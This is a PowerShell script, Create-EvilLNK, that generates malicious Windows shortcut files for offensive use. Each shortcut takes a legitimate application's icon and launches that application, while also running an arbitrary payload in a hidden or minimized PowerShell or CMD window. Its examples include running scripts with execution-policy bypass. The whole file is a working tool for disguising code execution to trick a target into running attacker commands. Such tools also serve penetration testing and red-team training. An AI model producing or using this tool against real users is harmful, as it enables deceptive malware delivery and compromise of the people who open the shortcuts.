function Create-EvilLNK {
	<#
		.SYNOPSIS
			A PowerShell script to generate malicious shortcut files.
			
		.DESCRIPTION
			This script generates a malicious shortcut file. When a target
			opens the file, both the non-malicious application and the
			provided payload will get executed. You may specify a shell
			(PowerShell or CMD). The script will default to PowerShell
			if no option is provided.
			
		.PARAMETER Shell
			The shell you want to execute the payload with. Defaults to PowerShell.
			Options (case insensitive): PowerShell, PS, CMD

		.PARAMETER Application
			Path to the non-malicious application you want to execute.
			Defaults to 'C:\Windows\explorer.exe'.
			
			Examples:
			# C:\Windows\explorer.exe
			# C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE
			# C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe

		.PARAMETER Payload
			The shell command(s) you want to execute. Defaults to 'calc.exe'.
			
			Use ';' to seperate PowerShell commands.
			Use '&&' to seperate CMD commands.

		.PARAMETER OutFile
			The name of the malicious shortcut file. Defaults to 'evil.lnk'.
			
		.EXAMPLE
			PS> Create-EvilLNK
			# Creates a malicious shortcut file using the default parameters.
			
		.EXAMPLE
			PS> Create-EvilLNK -Payload '.\script.bat'
			# Creates a malicious shortcut file that executes a CMD script.
			
		.EXAMPLE
			PS> Create-EvilLNK -Payload 'powershell -ExecutionPolicy Bypass .\script.ps1'
			# Creates a malicious shortcut file that executes a PowerShell script.
			
		.EXAMPLE
			PS> Create-EvilLNK PS 'C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE' 'echo World > Hello.txt' Outlook.lnk
			# Creates a malicious shortcut file using the parameters provided.
			
		.EXAMPLE
			PS> Create-EvilLNK CMD -Application 'C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE' -Payload 'echo World > Hello.txt' -OutFile Outlook.lnk
			# Creates a malicious shortcut file using the parameters provided.
	#>

	[CmdletBinding(DefaultParameterSetName = 'None')] param (
		[Parameter(Position = 0, Mandatory = $False)] [String] $Shell = "PowerShell",
		[Parameter(Position = 1, Mandatory = $False)] [String] $Application = "C:\Windows\explorer.exe",
		[Parameter(Position = 2, Mandatory = $False)] [String] $Payload = "calc.exe",
		[Parameter(Position = 3, Mandatory = $False)] [String] $OutFile = "evil.lnk"
	)

	if ($Shell -eq "PS" -or $Shell -eq "PowerShell") {
		Write-Host "[*] Shell: PowerShell" -ForegroundColor Yellow
		$Shell = "PowerShell"
	} elseif ($Shell -eq "CMD") {
		Write-Host "[*] Shell: CMD" -ForegroundColor Yellow
	} else {
		Write-Host "[!] Invalid shell specified: '$Shell'. Exiting..." -ForegroundColor Red
		return
	}

	Write-Host "[*] Application: $Application" -ForegroundColor Yellow
	Write-Host "[*] Payload: $Payload" -ForegroundColor Yellow
	
	if (-not $OutFile.EndsWith(".lnk")) {
		$OutFile = $OutFile + ".lnk"
	}
	
	Write-Host "[*] OutFile: $OutFile" -ForegroundColor Yellow

	$Shortcut = $(New-Object -comObject WScript.Shell).CreateShortcut($OutFile)
	if ($Shell -eq "PowerShell") {
		$Shortcut.TargetPath = "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
		$Shortcut.Arguments = "-WindowStyle hidden -Command start '$Application'; $Payload"
	} else {
		$Shortcut.TargetPath = "C:\Windows\system32\cmd.exe"
		$Shortcut.Arguments = "/min /C start """" ""$Application"" & $Payload"
	}
	$Shortcut.IconLocation = "$Application,0"
	$Shortcut.WindowStyle = 7 # minimized
	$Shortcut.Save()

	Write-Host "[+] Done" -ForegroundColor Green
}
